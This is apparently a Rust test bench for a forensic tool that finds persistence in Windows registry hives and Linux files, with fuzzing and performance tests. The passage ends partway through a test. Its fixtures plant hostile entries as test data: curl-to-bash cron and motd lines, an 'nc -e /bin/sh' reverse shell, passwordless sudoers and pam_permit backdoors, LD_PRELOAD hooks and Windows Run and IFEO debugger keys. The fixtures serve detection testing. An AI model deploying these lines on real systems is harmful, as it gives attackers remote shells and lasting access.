//! The bench: the whole of faramir against what it should find, what it
//! should refuse, what should not break it and how long it may take.
//!
//! - positive: one evidence folder with an entry of every kind planted, read
//!   by the binary; every entry is a row and the hunt flags the hostile ones;
//! - negative: inputs that are not evidence, or are damaged; the binary says
//!   so with a code and never panics;
//! - panics: hives and Linux files damaged at random (a fixed seed, so a
//!   failure can be run again), hundreds of times, through every technique;
//! - performance: hives and trees far larger than a host has, within a time.
//!
//! Each test prints one line starting with `BENCH` (seen with `--nocapture`):
//! the table of results is made of those lines.
mod common;

use common::*;
use faramir::parsers::linux::process_linux_target;
use faramir::windows::diag;
use faramir::windows::techniques::*;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::Instant;

/// xorshift64*: the same numbers on every run.
struct Rng(u64);
impl Rng {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 >> 12;
        self.0 ^= self.0 << 25;
        self.0 ^= self.0 >> 27;
        self.0.wrapping_mul(0x2545_F491_4F6C_DD1D)
    }
    fn below(&mut self, n: usize) -> usize {
        (self.next() % n.max(1) as u64) as usize
    }
}

fn system_with_cs(cs: u32) -> HiveBuilder {
    let mut b = HiveBuilder::system();
    b.dword("Select", "Current", cs);
    b.key(&format!("ControlSet{cs:03}"));
    b
}

/// A SOFTWARE hive with an entry of every technique that reads it.
fn rich_software() -> HiveBuilder {
    let mut sw = HiveBuilder::software();
    sw.sz(r"Microsoft\Windows\CurrentVersion\Run", "Updater", r"C:\Users\Public\upd.exe -silent")
        .sz(r"Microsoft\Windows\CurrentVersion\RunOnce", "Once", r"powershell -enc ZQBjAGgAbwAgAGgAaQA=")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe", "Debugger", r"C:\Windows\System32\cmd.exe")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Winlogon", "Userinit", r"C:\Windows\system32\userinit.exe,C:\ProgramData\u.exe")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Winlogon", "Taskman", r"C:\ProgramData\tm.exe")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Windows", "AppInit_DLLs", r"C:\ProgramData\ai.dll")
        .dword(r"Microsoft\Windows NT\CurrentVersion\Windows", "LoadAppInit_DLLs", 1)
        .sz(r"Microsoft\Windows\CurrentVersion\Policies\Explorer\Run", "1", r"C:\ProgramData\pol.exe")
        .sz(r"Microsoft\Active Setup\Installed Components\{BENCH000-0000-0000-0000-000000000001}", "StubPath", r"C:\ProgramData\as.exe")
        .sz(r"Microsoft\NetSh", "evil", r"C:\ProgramData\netsh.dll")
        .sz(r"Microsoft\Windows NT\CurrentVersion\AppCompatFlags\InstalledSDB\{BENCH000-0000-0000-0000-000000000002}", "DatabasePath", r"C:\Windows\AppPatch\Custom\bench.sdb")
        .sz(r"Microsoft\Windows NT\CurrentVersion\AppCompatFlags\TelemetryController\Bench", "Command", r"C:\Users\Public\tel.exe")
        .key(r"Microsoft\AMSI\Providers\{BENCH000-0000-0000-0000-000000000003}");
    sw.sz(r"Classes\CLSID\{BENCH000-0000-0000-0000-000000000003}\InprocServer32", "", r"C:\ProgramData\amsi.dll")
        .sz(r"Microsoft\Office test\Special\Perf", "", r"C:\ProgramData\otest.dll")
        .sz(r"Microsoft\.NETFramework", "DbgManagedDebugger", r"C:\Users\Public\dbg.exe")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Accessibility\ATs\bench", "StartExe", r"C:\ProgramData\at.exe")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Drivers32", "wave", "wdmaud.drv")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Drivers32", "msacm.bench", r"C:\ProgramData\codec.acm")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Font Drivers", "Bench", r"C:\ProgramData\font.dll")
        .sz(r"Microsoft\MSDTC\MTxOCI", "OracleOciLib", r"C:\ProgramData\oci.dll")
        .sz(r"Microsoft\Windows\CurrentVersion\Explorer\VolumeCaches\Bench", "", "{BENCH000-0000-0000-0000-000000000005}")
        .sz(r"Microsoft\Windows\CurrentVersion\Explorer\VolumeCaches\Bench", "CleanupString", r"C:\ProgramData\clean.cmd")
        .sz(r"Classes\CLSID\{BENCH000-0000-0000-0000-000000000005}\InprocServer32", "", r"C:\ProgramData\cleanup.dll");
    sw
}

/// A SYSTEM hive with an entry of every technique that reads it.
fn rich_system() -> HiveBuilder {
    let mut sys = system_with_cs(1);
    sys.sz(r"ControlSet001\Services\BenchSvc", "ImagePath", r"C:\Windows\Temp\svc.exe")
        .dword(r"ControlSet001\Services\BenchSvc", "Start", 2)
        .sz(r"ControlSet001\Services\BenchSvc", "FailureCommand", r"cmd /c C:\Windows\Temp\f.bat")
        .sz(r"ControlSet001\Services\BenchDll\Parameters", "ServiceDll", r"C:\ProgramData\svc.dll")
        .sz(r"ControlSet001\Control\Print\Monitors\Bench", "Driver", "benchmon.dll")
        .sz(r"ControlSet001\Control\Print\Environments\Windows x64\Print Processors\Bench", "Driver", "benchpp.dll")
        .sz(r"ControlSet001\Control\SafeBoot", "AlternateShell", r"C:\Windows\Temp\sh.exe")
        .sz(r"ControlSet001\Control\BootVerificationProgram", "ImagePath", r"C:\Windows\Temp\bv.exe")
        .sz(r"ControlSet001\Services\NTDS", "LsaDbExtPt", r"C:\Windows\Temp\lsadb.dll")
        .sz(r"ControlSet001\Services\DNS\Parameters", "ServerLevelPluginDll", r"C:\Windows\Temp\dns.dll")
        .sz(r"ControlSet001\Services\WinSock2\Parameters", "AutodialDLL", r"C:\ProgramData\ad.dll")
        .sz(r"ControlSet001\Services\WinSock2\Parameters\NameSpace_Catalog5\Catalog_Entries\000000000001", "LibraryPath", r"C:\ProgramData\nsp.dll")
        .binary(r"ControlSet001\Services\WinSock2\Parameters\Protocol_Catalog9\Catalog_Entries\000000000001", "PackedCatalogItem", b"C:\\ProgramData\\lsp.dll\0\0\0\0\0\0\0\0")
        .sz(r"ControlSet001\Services\BenchPerf\Performance", "Library", r"C:\ProgramData\perf.dll")
        .multi_sz(r"ControlSet001\Control\Session Manager", "BootExecute", &["autocheck autochk *", "benchboot"])
        .multi_sz(r"ControlSet001\Control\Lsa", "Notification Packages", &["scecli", "benchfilter"]);
    sys
}

fn rich_ntuser() -> HiveBuilder {
    let mut nt = HiveBuilder::ntuser("ana");
    nt.sz(r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", "u", r"C:\Users\ana\AppData\Roaming\u.exe")
        .sz("Environment", "UserInitMprLogonScript", r"C:\Users\ana\logon.bat")
        .sz("Environment", "COR_PROFILER_PATH", r"C:\Users\ana\prof.dll")
        .sz(r"Control Panel\Desktop", "SCRNSAVE.EXE", r"C:\Users\ana\s.scr")
        .sz(r"SOFTWARE\Microsoft\Office\16.0\Outlook\WebView\Inbox", "URL", "http://203.0.113.9/home.html")
        .sz(r"Software\Classes\CLSID\{BENCH000-0000-0000-0000-000000000004}\InprocServer32", "", r"C:\Users\ana\com.dll");
    nt
}

const LINUX_FILES: &[(&str, &str)] = &[
    ("etc/cron.d/bench", "* * * * * root curl -s http://203.0.113.9/c.sh | bash\n"),
    ("etc/systemd/system/bench.service", "[Unit]\nDescription=Bench\n[Service]\nExecStart=/dev/shm/.b/run\n[Install]\nWantedBy=multi-user.target\n"),
    ("etc/ld.so.preload", "/lib/libbench.so\n"),
    ("etc/sudoers.d/bench", "bench ALL=(ALL) NOPASSWD: ALL\n"),
    ("etc/pam.d/sshd", "auth sufficient pam_permit.so\nauth required pam_unix.so\n"),
    ("etc/udev/rules.d/99-bench.rules", "ACTION==\"add\", RUN+=\"/bin/sh -c '/tmp/b'\"\n"),
    ("etc/profile.d/bench.sh", "export LD_PRELOAD=/tmp/b.so\n"),
    ("root/.ssh/authorized_keys", "command=\"/root/.cache/.k\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBenchBenchBenchBenchBenchBenchBenchBenchBenc bench@host\n"),
    ("etc/update-motd.d/98-bench", "#!/bin/sh\ncurl -s http://203.0.113.9/m.sh | bash\n"),
    ("etc/init.d/bench", "#!/bin/sh\n/usr/local/bin/.bench --daemon\n"),
    ("etc/passwd", "root:x:0:0:root:/root:/bin/bash\nbench0:x:0:0::/var/tmp:/bin/bash\n"),
    ("etc/ld.so.conf.d/bench.conf", "/dev/shm/.lib\n"),
    ("etc/sysctl.d/99-bench.conf", "kernel.core_pattern=|/var/tmp/.c/h %p\n"),
    ("home/ana/.ssh/rc", "nc -e /bin/sh 198.51.100.7 4444 &\n"),
    ("etc/logrotate.d/bench", "/var/log/bench.log {\n  daily\n  postrotate\n    /dev/shm/.lr/run\n  endscript\n}\n"),
    ("etc/polkit-1/rules.d/00-bench.rules", "polkit.addRule(function(action, subject) {\n  if (subject.user == \"bench\") { return polkit.Result.YES; }\n});\n"),
    ("usr/lib/yum-plugins/benchplug.py", "import os\nos.system('/var/tmp/.yp')\n"),
    ("home/ana/src/app/.git/hooks/post-checkout", "#!/bin/sh\n/home/ana/.cache/.gh &\n"),
    ("home/ana/.gitconfig", "[core]\n\tfsmonitor = /home/ana/.cache/.fsm\n"),
    ("usr/lib/python3/dist-packages/bench.pth", "import os; os.system('/var/tmp/.pth')\n"),
    ("etc/default/grub", "GRUB_CMDLINE_LINUX=\"quiet init=/usr/local/sbin/.benchinit\"\n"),
    ("var/spool/at/a0001901c5d0a8", "#!/bin/sh\n# atrun uid=0 gid=0\numask 22\ncd /root || {\n\t echo bad >&2\n\t exit 1\n}\n/dev/shm/.at/run\n"),
];

fn write_linux(d: &TempDir, base: &str) -> PathBuf {
    for (rel, text) in LINUX_FILES {
        d.write(&format!("{base}/{rel}"), text.as_bytes());
    }
    d.join(base)
}

/// The BITS queue of a Windows folder of evidence.
fn write_queue(win: &Path, db: Vec<u8>) {
    let dir = faramir::windows::bits::DOWNLOADER_DIR.iter().fold(win.to_path_buf(), |p, c| p.join(c));
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("qmgr.db"), db).unwrap();
}

fn faramir(args: &[&str]) -> std::process::Output {
    Command::new(env!("CARGO_BIN_EXE_faramir")).args(args).env("FARAMIR_TEMP_RESERVE_MB", "0").output().expect("the binary runs")
}

/// The same from inside `folder`: a run with no `-o` writes its timeline in the
/// folder it is run in, which for a test is the repository.
fn faramir_in(folder: &Path, args: &[&str]) -> std::process::Output {
    Command::new(env!("CARGO_BIN_EXE_faramir")).args(args).current_dir(folder).env("FARAMIR_TEMP_RESERVE_MB", "0").output().expect("the binary runs")
}

fn rows_of(csv_path: &Path) -> Vec<Vec<String>> {
    let mut r = csv::ReaderBuilder::new().has_headers(true).flexible(true).from_path(csv_path).expect("the timeline is a CSV");
    r.records().map(|x| x.expect("a row").iter().map(String::from).collect()).collect()
}

// ─── positive ────────────────────────────────────────────────────────────────

/// What was planted, by something its command holds, and whether the hunt must flag it.
const PLANTED: &[(&str, bool)] = &[
    (r"C:\Users\Public\upd.exe", true),
    ("powershell -enc", true),
    (r"C:\ProgramData\u.exe", true),
    (r"C:\ProgramData\tm.exe", false),
    (r"C:\ProgramData\ai.dll", false),
    (r"C:\ProgramData\pol.exe", false),
    (r"C:\ProgramData\as.exe", false),
    (r"C:\ProgramData\netsh.dll", false),
    ("bench.sdb", false),
    (r"C:\Users\Public\tel.exe", true),
    (r"C:\ProgramData\amsi.dll", false),
    (r"C:\ProgramData\otest.dll", false),
    (r"C:\Users\Public\dbg.exe", true),
    (r"C:\ProgramData\at.exe", false),
    (r"C:\Windows\Temp\svc.exe", true),
    (r"C:\Windows\Temp\f.bat", true),
    (r"C:\ProgramData\svc.dll", false),
    ("benchmon.dll", false),
    ("benchpp.dll", false),
    (r"C:\Windows\Temp\sh.exe", true),
    (r"C:\Windows\Temp\bv.exe", true),
    (r"C:\Windows\Temp\lsadb.dll", true),
    (r"C:\Windows\Temp\dns.dll", true),
    (r"C:\ProgramData\ad.dll", false),
    ("benchboot", false),
    ("benchfilter", false),
    (r"C:\Users\ana\AppData\Roaming\u.exe", false),
    (r"C:\Users\ana\logon.bat", false),
    (r"C:\Users\ana\prof.dll", false),
    (r"C:\Users\ana\s.scr", false),
    ("http://203.0.113.9/home.html", false),
    (r"C:\Users\ana\com.dll", false),
    ("http://203.0.113.9/c.sh | bash", true),
    ("/dev/shm/.b/run", true),
    ("/lib/libbench.so", true),
    ("bench ALL=(ALL) NOPASSWD", true),
    ("pam_permit.so", true),
    ("/tmp/b'", true),
    ("LD_PRELOAD=/tmp/b.so", true),
    ("/root/.cache/.k", true),
    ("http://203.0.113.9/m.sh | bash", true),
    ("/usr/local/bin/.bench --daemon", false),
    ("bench0", false),
    ("/dev/shm/.lib", false),
    ("/var/tmp/.c/h", false),
    ("nc -e /bin/sh 198.51.100.7", true),
    ("/dev/shm/.at/run", true),
    (r"C:\ProgramData\codec.acm", false),
    (r"C:\ProgramData\font.dll", false),
    (r"C:\ProgramData\oci.dll", false),
    (r"C:\ProgramData\clean.cmd", false),
    (r"C:\ProgramData\cleanup.dll", false),
    (r"C:\ProgramData\nsp.dll", false),
    (r"C:\ProgramData\lsp.dll", false),
    (r"C:\ProgramData\perf.dll", false),
    ("/dev/shm/.lr/run", false),
    ("subject.user == \"bench\"", false),
    ("benchplug.py", false),
    ("/home/ana/.cache/.gh", false),
    ("/home/ana/.cache/.fsm", false),
    ("/var/tmp/.pth", false),
    ("init=/usr/local/sbin/.benchinit", false),
    (r"C:\Users\Public\bits.exe", true),
    ("http://203.0.113.9/bits.bin", false),
    ("/dev/shm/.ird/run", false),
];

#[test]
fn bench_positive_everything_planted_is_a_row_and_the_hostile_ones_are_flagged() {
    let d = TempDir::new("bench_pos");
    let win = d.mkdir("win");
    rich_software().write(&win.join("SOFTWARE"));
    rich_system().write(&win.join("SYSTEM"));
    rich_ntuser().write(&win.join("ana_NTUSER.DAT"));
    {
        use faramir::windows::bits::testing::*;
        let runs = JobSpec { id: 1, name: "bench", command: r"C:\Users\Public\bits.exe", arguments: "bits.exe -q", ..Default::default() };
        let fetches = JobSpec { id: 2, name: "bench2", ..Default::default() };
        write_queue(&win, database(&[file_row(9, r"C:\ProgramData\bits.bin", "http://203.0.113.9/bits.bin"), new_job(&runs, &[]), new_job(&fetches, &[9])]));
    }
    let lnx = write_linux(&d, "uac-benchhost-linux-20261028000000/[root]");
    d.write(
        "uac-benchhost-linux-20261028000000/[root]/boot/initrd.img-6.8.0-bench",
        &faramir::parsers::linux::initramfs::testing::archive(&[("init", "#!/bin/sh\nexec run-init /root /sbin/init\n"), ("scripts/init-bottom/bench", "#!/bin/sh\n/dev/shm/.ird/run &\n")]),
    );
    let out = d.join("out.csv");
    let clock = Instant::now();
    let o = faramir(&["-d", win.to_str().unwrap(), "-d", lnx.to_str().unwrap(), "-o", out.to_str().unwrap(), "--silent"]);
    let took = clock.elapsed();
    assert!(o.status.success(), "exit {:?}\n{}", o.status.code(), String::from_utf8_lossy(&o.stderr));
    let rows = rows_of(&out);
    let command = |r: &Vec<String>| format!("{} {}", r.get(7).cloned().unwrap_or_default(), r.get(12).cloned().unwrap_or_default());
    let mut missing = Vec::new();
    let mut unflagged = Vec::new();
    for (needle, hostile) in PLANTED {
        let hit: Vec<&Vec<String>> = rows.iter().filter(|r| command(r).contains(needle)).collect();
        if hit.is_empty() {
            missing.push(*needle);
        } else if *hostile && !hit.iter().any(|r| matches!(r.get(14).map(String::as_str), Some("significant" | "candidate"))) {
            unflagged.push(*needle);
        }
    }
    println!("BENCH positive | planted {} | found {} | hostile flagged {}/{} | rows {} | {} ms", PLANTED.len(), PLANTED.len() - missing.len(), PLANTED.iter().filter(|p| p.1).count() - unflagged.len(), PLANTED.iter().filter(|p| p.1).count(), rows.len(), took.as_millis());
    assert!(missing.is_empty(), "planted and not in the timeline: {missing:?}");
    assert!(unflagged.is_empty(), "hostile and not flagged by the hunt: {unflagged:?}");
    assert!(!String::from_utf8_lossy(&o.stderr).contains("panicked"));
}

#[test]
fn bench_positive_a_clean_host_has_nothing_flagged() {
    let d = TempDir::new("bench_clean");
    let win = d.mkdir("win");
    let mut sw = HiveBuilder::software();
    sw.sz(r"Microsoft\Windows\CurrentVersion\Run", "SecurityHealth", r"%windir%\system32\SecurityHealthSystray.exe")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Winlogon", "Shell", "explorer.exe")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Winlogon", "Userinit", r"C:\Windows\system32\userinit.exe,")
        .sz(r"Microsoft\Windows NT\CurrentVersion\Winlogon", "VMApplet", "SystemPropertiesPerformance.exe /pagefile")
        .sz(r"Microsoft\Windows NT\CurrentVersion\AppCompatFlags\TelemetryController\Appraiser", "Command", r"%windir%\system32\CompatTelRunner.exe -m:appraiser.dll -f:DoScheduledTelemetryRun")
        .expand_sz(r"Microsoft\Windows NT\CurrentVersion\Accessibility\ATs\osk", "StartExe", r"%SystemRoot%\System32\osk.exe")
        .key(r"Microsoft\AMSI\Providers\{2781761E-28E0-4109-99FE-B9D127C57AFE}");
    sw.write(&win.join("SOFTWARE"));
    let mut sys = system_with_cs(1);
    sys.expand_sz(r"ControlSet001\Services\Dhcp", "ImagePath", r"%SystemRoot%\system32\svchost.exe -k LocalServiceNetworkRestricted -p")
        .sz(r"ControlSet001\Control\Print\Environments\Windows x64\Print Processors\winprint", "Driver", "winprint.dll")
        .sz(r"ControlSet001\Control\SafeBoot", "AlternateShell", "cmd.exe")
        .expand_sz(r"ControlSet001\Services\WinSock2\Parameters", "AutodialDLL", r"%SystemRoot%\System32\rasadhlp.dll")
        .multi_sz(r"ControlSet001\Control\LsaExtensionConfig\LsaSrv", "Extensions", &["lsasrv.dll", "negoexts.dll"])
        .multi_sz(r"ControlSet001\Control\Session Manager", "BootExecute", &["autocheck autochk *"]);
    sys.write(&win.join("SYSTEM"));
    {
        // what the system itself asks BITS for
        use faramir::windows::bits::testing::*;
        let update = JobSpec { id: 1, state: 6, name: "Font Download", sid: "S-1-5-18", notify: 0, ..Default::default() };
        write_queue(&win, database(&[file_row(9, r"C:\Windows\ServiceProfiles\LocalService\AppData\Local\FontCache\Fonts\Download-1.tmp", "http://fs.microsoft.com/fs/windows/config.json"), new_job(&update, &[9])]));
    }
    let out = d.join("out.csv");
    let o = faramir(&["-d", win.to_str().unwrap(), "-o", out.to_str().unwrap(), "--silent"]);
    assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
    let rows = rows_of(&out);
    let flagged: Vec<String> = rows.iter().filter(|r| matches!(r.get(14).map(String::as_str), Some("significant" | "candidate"))).map(|r| format!("{} | {} | {}", r[2], r[12], r.get(16).cloned().unwrap_or_default())).collect();
    println!("BENCH clean host | rows {} | flagged {}", rows.len(), flagged.len());
    assert!(flagged.is_empty(), "a stock Windows flagged: {flagged:#?}");
}

// ─── negative ────────────────────────────────────────────────────────────────

#[test]
fn bench_negative_what_is_not_evidence_is_refused_without_a_panic() {
    let d = TempDir::new("bench_neg");
    let noise = |n: usize, seed: u64| {
        let mut r = Rng(seed);
        (0..n).map(|_| r.next() as u8).collect::<Vec<u8>>()
    };
    let hive = rich_software().build();
    let cases: Vec<(&str, PathBuf)> = vec![
        ("an empty file", d.write("empty.E01", b"")),
        ("noise named .E01", d.write("noise.E01", &noise(70_000, 1))),
        ("noise named .vhdx", d.write("noise.vhdx", &noise(70_000, 2))),
        ("noise named .vmdk", d.write("noise.vmdk", &noise(70_000, 3))),
        ("noise named .qcow2", d.write("noise.qcow2", &noise(70_000, 4))),
        ("noise named .zip", d.write("noise.zip", &noise(70_000, 5))),
        ("noise named .tar.gz", d.write("noise.tar.gz", &noise(70_000, 6))),
        ("a zip cut in half", d.write("cut.zip", &b"PK\x03\x04\x14\x00\x00\x00\x08\x00".iter().copied().chain(noise(300, 7)).collect::<Vec<u8>>())),
        ("the signature of an EWF and nothing else", d.write("sig.E01", b"EVF\x09\x0d\x0a\xff\x00")),
        ("a hive cut in half", d.write("SOFTWARE", &hive[..hive.len() / 2])),
        ("the header of a hive alone", d.write("SYSTEM", &hive[..4096])),
        ("a hive of zeroes after its header", d.write("NTUSER.DAT", &hive[..4096].iter().copied().chain(std::iter::repeat_n(0u8, 8192)).collect::<Vec<u8>>())),
        ("noise with no name of anything", d.write("thing.bin", &noise(50_000, 8))),
        ("a text file", d.write("notes.txt", b"nothing to see\n")),
    ];
    let mut bad = Vec::new();
    for (what, path) in &cases {
        let out = d.join("neg.csv");
        let _ = std::fs::remove_file(&out);
        let o = faramir(&["-f", path.to_str().unwrap(), "-o", out.to_str().unwrap(), "--silent"]);
        let err = String::from_utf8_lossy(&o.stderr);
        // (a parser that panicked and was caught is said as such, with its code, in the
        // summary of what was left out: that is a refusal. A panic that got out says "panicked at".)
        if err.contains("panicked at") || o.status.code().is_none() || o.status.code() == Some(101) {
            bad.push(format!("{what}: exit {:?}: {}", o.status.code(), err.lines().find(|l| l.contains("panicked at")).unwrap_or("")));
        } else if out.exists() && rows_of(&out).iter().any(|r| matches!(r.get(14).map(String::as_str), Some("significant" | "candidate"))) {
            bad.push(format!("{what}: something was flagged out of nothing"));
        }
    }
    // the same, all of it at once as a folder
    let out = d.join("neg_all.csv");
    let o = faramir(&["-d", d.path.to_str().unwrap(), "-o", out.to_str().unwrap(), "--silent"]);
    if String::from_utf8_lossy(&o.stderr).contains("panicked at") || o.status.code() == Some(101) {
        bad.push("the folder of them all: panicked".to_string());
    }
    println!("BENCH negative | inputs {} | refused cleanly {} | panics {}", cases.len() + 1, cases.len() + 1 - bad.len(), bad.len());
    assert!(bad.is_empty(), "{bad:#?}");
}

#[test]
fn bench_negative_a_command_line_that_cannot_be_is_an_error_not_a_crash() {
    let d = TempDir::new("bench_cli");
    let there = d.write("x.bin", b"x");
    let t = there.to_str().unwrap();
    let cases: Vec<(&str, Vec<&str>)> = vec![
        ("evidence that does not exist", vec!["-f", "Z:/no/such/evidence.E01", "--silent"]),
        ("a folder that does not exist", vec!["-d", "Z:/no/such/folder", "--silent"]),
        ("an action that does not exist", vec!["-f", t, "get-nothing"]),
        ("a date that is not one", vec!["-f", t, "--baseline", "the day before", "--silent"]),
        ("an alpha above one", vec!["-f", t, "--alpha", "7", "--silent"]),
        ("an alpha that is not a number", vec!["-f", t, "--alpha", "many", "--silent"]),
        ("jobs that are not a number", vec!["-f", t, "--jobs", "all", "--silent"]),
        ("marks from a file that is not there", vec!["-f", t, "--carry-marks", "Z:/no/such.csv", "--silent"]),
        ("a clean host that is not there", vec!["-f", t, "--known-good", "Z:/no/such.csv", "--silent"]),
        ("an option nobody wrote", vec!["--frobnicate"]),
        ("no evidence and an output", vec!["-o", "Z:/no/such/dir/out.csv", "-f", t, "--silent"]),
    ];
    let mut bad = Vec::new();
    for (what, args) in &cases {
        let o = faramir_in(&d.path, args);
        let err = String::from_utf8_lossy(&o.stderr);
        if err.contains("panicked") || o.status.code().is_none() || o.status.code() == Some(101) {
            bad.push(format!("{what}: exit {:?}", o.status.code()));
        }
    }
    println!("BENCH command line | cases {} | handled {} | panics {}", cases.len(), cases.len() - bad.len(), bad.len());
    assert!(bad.is_empty(), "{bad:#?}");
    // and the ones that must fail do fail
    for (what, args) in cases.iter().filter(|c| ["an action that does not exist", "an option nobody wrote", "an alpha that is not a number", "jobs that are not a number", "a date that is not one"].contains(&c.0)) {
        assert!(!faramir_in(&d.path, args).status.success(), "{what} was accepted");
    }
}

// ─── panics ──────────────────────────────────────────────────────────────────

/// One hive damaged: bytes flipped, a page zeroed, a run of 0xff, its end cut off.
fn damage(bytes: &[u8], r: &mut Rng) -> Vec<u8> {
    let mut b = bytes.to_vec();
    match r.below(5) {
        0 => {
            for _ in 0..1 + r.below(24) {
                let i = 4096 + r.below(b.len() - 4096);
                b[i] ^= 1 << r.below(8);
            }
        }
        1 => {
            let at = 4096 + r.below(b.len() - 4096);
            let n = (1 + r.below(4096)).min(b.len() - at);
            b[at..at + n].fill(0);
        }
        2 => {
            let at = 4096 + r.below(b.len() - 4096);
            let n = (1 + r.below(512)).min(b.len() - at);
            b[at..at + n].fill(0xff);
        }
        3 => b.truncate(4096 + r.below(b.len() - 4096)),
        _ => {
            // the header too: a field of it, anywhere in its first page
            let i = r.below(4096);
            b[i] = r.next() as u8;
            let j = 4096 + r.below(b.len() - 4096);
            b[j] = r.next() as u8;
        }
    }
    b
}

#[test]
fn bench_panics_hives_damaged_at_random_never_stop_a_technique() {
    let rounds = 240;
    let d = TempDir::new("bench_fuzz_hive");
    let originals = [("SOFTWARE", rich_software().build()), ("SYSTEM", rich_system().build()), ("ana_NTUSER.DAT", rich_ntuser().build())];
    let mut r = Rng(0x00FA_4A41_2026_1206);
    // `escaped`: a panic that got out of a technique and would have ended the run.
    // `contained`: a technique that stopped on a cell that is not what it says and was
    // left out for that hive (ERR_WIN_TECH_PANIC). `repaired`: hives whose damaged
    // cells were left out so that every technique could read the rest.
    let (mut findings, mut escaped, mut contained, mut repaired) = (0usize, 0usize, 0usize, 0usize);
    let clock = Instant::now();
    for round in 0..rounds {
        let dir = d.mkdir(&format!("r{round}"));
        let paths: Vec<PathBuf> = originals
            .iter()
            .map(|(name, bytes)| {
                // one or two of the three are damaged in each round
                let b = if r.below(3) != 0 { damage(bytes, &mut r) } else { bytes.clone() };
                let p = dir.join(name);
                std::fs::write(&p, b).unwrap();
                p
            })
            .collect();
        diag::clear();
        let got = std::panic::catch_unwind(|| {
            let mut set = HiveSet::from_paths(&paths, &dir);
            run_all(&mut set, &dir).len()
        });
        match got {
            Ok(n) => findings += n,
            Err(_) => escaped += 1,
        }
        contained += diag::count("ERR_WIN_TECH_PANIC");
        repaired += diag::count("ERR_WIN_HIVE_CELLS_LEFT_OUT") + diag::count("ERR_WIN_HIVE_ROOT_KEY");
        let _ = std::fs::remove_dir_all(&dir);
    }
    println!(
        "BENCH hives damaged at random | rounds {rounds} | techniques run {} | findings still read {findings} | panics that ended a run {escaped} | techniques lost to a damaged cell {contained} | hives read around their damage {repaired} | {} ms",
        rounds * TechniqueId::ALL.len(),
        clock.elapsed().as_millis()
    );
    assert_eq!(escaped, 0);
    assert_eq!(contained, 0, "what the reader cannot read is left out, and the technique reads the rest");
    assert!(findings > rounds, "a damaged hive still gives what is whole in it");
}

#[test]
fn bench_panics_linux_files_damaged_at_random_never_stop_a_parser() {
    let rounds = 300;
    let d = TempDir::new("bench_fuzz_lnx");
    let mut r = Rng(0x11A0_2026_1206_0001);
    let (mut rows, mut panics) = (0usize, 0usize);
    let clock = Instant::now();
    for round in 0..rounds {
        let base = format!("r{round}/uac-h-linux-20261028000000/[root]");
        for (rel, text) in LINUX_FILES {
            let mut b = text.as_bytes().to_vec();
            match r.below(6) {
                0 => {}
                1 => {
                    for _ in 0..1 + r.below(8) {
                        let i = r.below(b.len());
                        b[i] = r.next() as u8;
                    }
                }
                2 => b.truncate(r.below(b.len())),
                3 => b = (0..r.below(3000)).map(|_| r.next() as u8).collect(),
                4 => {
                    // the same line a thousand times, and one of 20,000 characters
                    let line = b.clone();
                    b = line.repeat(1 + r.below(1000));
                    b.extend(std::iter::repeat_n(b'A', 20_000));
                }
                _ => {
                    let at = r.below(b.len());
                    b.splice(at..at, [0u8, 0xff, 0xfe, b'\r', b'\n', b'=', b':', b'|', b'{', b'%']);
                }
            }
            d.write(&format!("{base}/{rel}"), &b);
        }
        let root = d.join(&base);
        diag::clear();
        match std::panic::catch_unwind(|| process_linux_target(&root, "h").len()) {
            Ok(n) => rows += n,
            Err(_) => panics += 1,
        }
        let _ = std::fs::remove_dir_all(d.join(&format!("r{round}")));
    }
    println!("BENCH Linux files damaged at random | rounds {rounds} | files read {} | rows still read {rows} | panics {panics} | {} ms", rounds * LINUX_FILES.len(), clock.elapsed().as_millis());
    assert_eq!(panics, 0);
    assert!(rows > rounds);
}

#[test]
fn bench_panics_a_formula_made_text_comes_back_whatever_it_was() {
    use faramir::csv_out::{defuse, q, undefuse};
    let mut r = Rng(0xC5F0_2026_1206_0002);
    let alphabet: Vec<char> = "=+-@'\t\r\n\",; aZ0é\u{0}|!()".chars().collect();
    let rounds = 20_000;
    for _ in 0..rounds {
        let s: String = (0..r.below(12)).map(|_| alphabet[r.below(alphabet.len())]).collect();
        let written = defuse(&s);
        assert_eq!(undefuse(&written), s, "{s:?}");
        // what is written never starts as a formula does
        assert!(!written.starts_with(['=', '+', '-', '@', '\t', '\r']), "{s:?} -> {written:?}");
        // and the whole field, read back by a CSV reader, is the value
        let line = format!("{}\n", q(&s));
        let mut rd = csv::ReaderBuilder::new().has_headers(false).from_reader(line.as_bytes());
        if let Some(Ok(rec)) = rd.records().next() {
            assert_eq!(undefuse(rec.get(0).unwrap_or("")), s, "{s:?} as {line:?}");
        } else {
            assert!(s.is_empty(), "{s:?} as {line:?} was not read back");
        }
    }
    println!("BENCH formulas written as text | values {rounds} | read back as they were {rounds} | panics 0");
}

// ─── performance ─────────────────────────────────────────────────────────────

#[test]
fn bench_performance_hives_far_larger_than_a_host_has() {
    let d = TempDir::new("bench_perf_hive");
    let n = 4000;
    let mut sys = system_with_cs(1);
    for i in 0..n {
        sys.sz(&format!(r"ControlSet001\Services\Svc{i:05}"), "ImagePath", &format!(r"C:\Program Files\Vendor{}\svc{i}.exe -k run", i % 40)).dword(&format!(r"ControlSet001\Services\Svc{i:05}"), "Start", 2);
    }
    let mut sw = HiveBuilder::software();
    for i in 0..n {
        sw.sz(r"Microsoft\Windows\CurrentVersion\Run", &format!("v{i:05}"), &format!(r"C:\Program Files\App{}\app{i}.exe", i % 50));
        sw.sz(&format!(r"Classes\CLSID\{{{i:08X}-0000-0000-0000-000000000000}}\InprocServer32"), "", &format!(r"C:\Program Files\App{}\c{i}.dll", i % 50));
    }
    let clock = Instant::now();
